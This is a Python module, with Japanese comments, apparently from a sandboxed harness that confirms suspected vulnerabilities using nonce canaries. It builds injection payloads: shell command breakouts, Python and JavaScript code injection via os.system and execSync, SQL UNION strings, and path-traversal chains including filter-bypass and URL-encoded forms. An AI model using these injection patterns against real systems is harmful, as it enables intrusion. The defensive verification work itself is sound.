"""ペイロードとオラクル(ホスト側)。

鍵は「評価依存カナリア」。成功の証拠(ノンス)を PoC のソースに書けないようにし、
対象コードがペイロードを解釈したときにだけノンスが生まれる形にする。そのため
ノンスは分割してペイロードに入れ、連結済みの値は PoC にも再生成のフィードバック
にも渡さない。

照合は前方一致にする。ペイロードがコマンドの途中に入ると、後続の引数が printf の
追加引数になってカナリアの末尾に付く【実測】。完全一致を要求すると、本当に注入
できているのに「再現しなかった」と読んでしまう。健全性は Lint(連結済みノンスが
ソースに現れない)と Run N(シンクを無害化すると非発火)が担保しており、照合が完全
一致か前方一致かには依らない。
"""
from __future__ import annotations

import secrets
from dataclasses import dataclass

# 短い名前(--classes の値)で扱う。detect の vuln_class からはここで引き直す
KINDS = ("cmdi", "sqli", "path", "codeinj", "ssrf", "deser")
KIND_OF_CLASS = {
    "command_injection": "cmdi", "sql_injection": "sqli", "path_traversal": "path",
    "code_injection": "codeinj", "ssrf": "ssrf", "insecure_deserialization": "deser",
}

# オラクルの種類。canary=カナリアファイルの内容、secret=秘密値の出現、listener=待ち受け到達
ORACLE = {"cmdi": "canary", "codeinj": "canary", "deser": "canary",
          "sqli": "secret", "path": "secret", "ssrf": "listener"}

# 言語ごとに検証できるクラス。JS の sqli / deser はフックも fixture も用意していない
SUPPORTED = {
    "python": frozenset(KINDS),
    "javascript": frozenset({"cmdi", "codeinj", "path", "ssrf"}),
}
# フックがない組み合わせ(Run N を省略し、証拠レベルは medium 止まり)
NO_HOOK = {("javascript", "codeinj")}

SECRET_FILE_NAME = "vv-secret.txt"
# 隔離の中の、作業ディレクトリ(/work)の外にも秘密ファイルを置く。/work の中だけだと、
# カレントディレクトリをルートとして正しく守っている対象が「ルートの中」として読めてしまう
OUTSIDE_DIR = "/vv-outside"
_DEEP = 8                   # 遡る段数。対象のルートがこれより深いと届かない
BENIGN_FILE_NAME = "benign.txt"
CANARY_NAME = "c"

_ALPHABET = "abcdefghijkmnpqrstuvwxyz23456789"     # 紛らわしい文字を除いた英数字
_PART_LEN = 6
_REDACTED = "<伏せ字>"


@dataclass(frozen=True)
class Nonce:
    """分割したノンス。joined はシェルや評価器が連結したときにだけ現れる。"""
    parts: tuple[str, ...]

    @property
    def joined(self) -> str:
        return "".join(self.parts)


@dataclass(frozen=True)
class Variant:
    name: str
    payload: str        # ssrf は {port} を含む。実行の直前に埋める


def _token(n: int = _PART_LEN) -> str:
    return "".join(secrets.choice(_ALPHABET) for _ in range(n))


def token(n: int = 8) -> str:
    """推測されたくない一時ファイル名などに使う短い乱数。"""
    return _token(n)


def new_nonce(parts: int = 2) -> Nonce:
    return Nonce(tuple(_token() for _ in range(parts)))


def new_secret() -> str:
    """SQL注入とパストラバーサルのオラクルが探す値。PoC には渡さない。"""
    return "vvs-" + _token(16)


# --- クラス別のペイロード ---

def _shell_write(nonce: Nonce) -> str:
    """シェルが評価したときだけノンスが連結される書き込み。

    printf は書式を引数がなくなるまで繰り返すので、ペイロードの後ろに元のコマンドの
    残りが続くと、その残りもカナリアに書かれる。終端子付きの変種で exact、終端子なしの
    変種で prefix になるのが期待どおりの姿で、Run X では両方を流す。
    """
    return f'printf %s%s {" ".join(nonce.parts)} > "$CANARY_DIR/{CANARY_NAME}"'


def _cmdi(nonce: Nonce) -> list[Variant]:
    write = _shell_write(nonce)
    return [
        Variant("semicolon", f"; {write} #"),
        Variant("semicolon_bare", f"; {write}"),          # 終端子なし(prefix になる想定)
        Variant("and", f"&& {write} #"),
        Variant("pipe", f"| {write} #"),
        Variant("subshell", f"$({write}) #"),
        Variant("backtick", f"`{write}` #"),
        # クォートの中に入る場合。# はクォートを閉じた後の、空白に続く単語の先頭でだけ効く
        Variant("single_quote_break", f"'; {write} #"),
        Variant("double_quote_break", f'"; {write} #'),
        Variant("newline", f"\n{write}\n"),
    ]


def _py_write(nonce: Nonce, q: str) -> str:
    """CANARY_DIR にノンスを書く Python の式。q はソースで使う引用符。"""
    a, b = nonce.parts[0], "".join(nonce.parts[1:])
    env = f"__import__({q}os{q}).environ[{q}CANARY_DIR{q}]"
    return (f"__import__({q}builtins{q}).open({env}+{q}/{CANARY_NAME}{q},{q}w{q})"
            f".write({q}{a}{q}+{q}{b}{q})")


def _js_write(nonce: Nonce, q: str) -> str:
    a, b = nonce.parts[0], "".join(nonce.parts[1:])
    return (f"require({q}fs{q}).writeFileSync(process.env.CANARY_DIR+{q}/{CANARY_NAME}{q},"
            f"{q}{a}{q}+{q}{b}{q})")


def _codeinj(nonce: Nonce, language: str) -> list[Variant]:
    write = _shell_write(nonce)
    if language == "python":
        single, double = _py_write(nonce, "'"), _py_write(nonce, '"')
        return [
            Variant("expr_open", single),
            Variant("expr_system", f"__import__('os').system('{write}')"),
            # exec 用の文の形。eval には渡せないが、exec / compile には通る
            Variant("stmt_exec", "import os\n" + single),
            Variant("quote_break_double", f'"+str({single})+"'),
            Variant("quote_break_single", f"'+str({double})+'"),
        ]
    single, double = _js_write(nonce, "'"), _js_write(nonce, '"')
    return [
        Variant("expr_require_fs", single),
        Variant("expr_exec", f"require('child_process').execSync('{write}')"),
        Variant("quote_break_double", f'"+{single}+"'),
        Variant("quote_break_single", f"'+{double}+'"),
    ]


def _sqli() -> list[Variant]:
    out = []
    for quoted in (True, False):
        for cols in (1, 2, 3):
            columns = ", ".join(["secret"] * cols)
            head = "'" if quoted else "0"
            out.append(Variant(f"{'quote' if quoted else 'bare'}_{cols}col",
                               f"{head} UNION SELECT {columns} FROM __vv_secret--"))
    return out


def _path() -> list[Variant]:
    """depth1〜3 は fixture の想定ルートから、それ以外はどこからでも秘密ファイルに届く形。

    対象が自分で決めたディレクトリ("./data/" + 入力 など)を使うと、その深さは
    分からない。"/" より上には行けないので、余分に遡ってから入り直す。
    """
    name = SECRET_FILE_NAME
    outside = f"{OUTSIDE_DIR.strip('/')}/{name}"
    return [
        Variant("depth1", f"../{name}"),
        Variant("depth2", f"../../{name}"),
        Variant("depth3", f"../../../{name}"),
        Variant("deep", "../" * _DEEP + outside),
        # 単純な "../" の削除をすり抜ける形
        Variant("dotdot_slash", "....//" * _DEEP + outside),
        Variant("urlencoded", "..%2f" * _DEEP + outside.replace("/", "%2f")),
        Variant("absolute", f"{OUTSIDE_DIR}/{name}"),
    ]


def _ssrf(nonce: Nonce) -> list[Variant]:
    # ペイポード自体にノンスが入るので、出力の文字列一致では判定しない(待ち受け到達のみ)
    return [
        Variant("loopback_ip", f"http://127.0.0.1:{{port}}/vv/{nonce.joined}"),
        Variant("loopback_name", f"http://localhost:{{port}}/vv/{nonce.joined}"),
    ]


def _deser() -> list[Variant]:
    # ガジェットはハーネスが組み立てる。ここでは変種の名前だけを決める
    return [Variant("reduce_open_write", "reduce_open_write"),
            Variant("reduce_system", "reduce_system")]


def variants(kind: str, language: str, nonce: Nonce) -> list[Variant]:
    """そのクラスで流す全変種。payload_variants の申告によらず全部流す。

    LLM の呼び出しは増えず、隔離内の実行回数だけが増える。変種を絞ると
    「この形では刺さらなかっただけ」を「再現しなかった」と読む危険がある。
    """
    if kind == "cmdi":
        return _cmdi(nonce)
    if kind == "codeinj":
        return _codeinj(nonce, language)
    if kind == "sqli":
        return _sqli()
    if kind == "path":
        return _path()
    if kind == "ssrf":
        return _ssrf(nonce)
    if kind == "deser":
        return _deser()
    raise ValueError(f"ペイロードを持たないクラス: {kind}")


def benign(kind: str) -> str:
    """良性入力。ssrf は {port} を実行の直前に埋める。"""
    return {
        "cmdi": BENIGN_FILE_NAME,
        "codeinj": "1+1",
        "sqli": "alice",
        "path": BENIGN_FILE_NAME,
        "ssrf": "http://127.0.0.1:{port}/vv/benign",
        "deser": "benign",          # ハーネスが無害な pickle を作る
    }[kind]


# --- オラクルの照合 ---

def match_canary(content: str, nonce: Nonce) -> tuple[str | None, str]:
    """カナリアの内容と、連結済みノンスとの前方一致。(種類, ノンスより後ろの残り)。"""
    if not content.startswith(nonce.joined):
        return None, ""
    rest = content[len(nonce.joined):]
    if not rest:
        return "exact", ""
    return "prefix", _escape(rest[:64])


def _escape(text: str) -> str:
    return "".join(c if c.isprintable() else repr(c)[1:-1] for c in text)


def found_secret(secret: str, *texts: str) -> bool:
    return any(secret in (text or "") for text in texts)


def redact(text: str, values) -> str:
    """ノンス・秘密値を伏せる。記録にも再生成のフィードバックにも、これを通して渡す。"""
    for value in sorted({v for v in values if v}, key=len, reverse=True):
        text = text.replace(value, _REDACTED)
    return text


def secrets_of(nonce: Nonce, secret: str | None) -> list[str]:
    """伏せる対象。分割した各部分も含める(つなぎ直せてしまうため)。"""
    values = [nonce.joined, *nonce.parts]
    return values + [secret] if secret else values
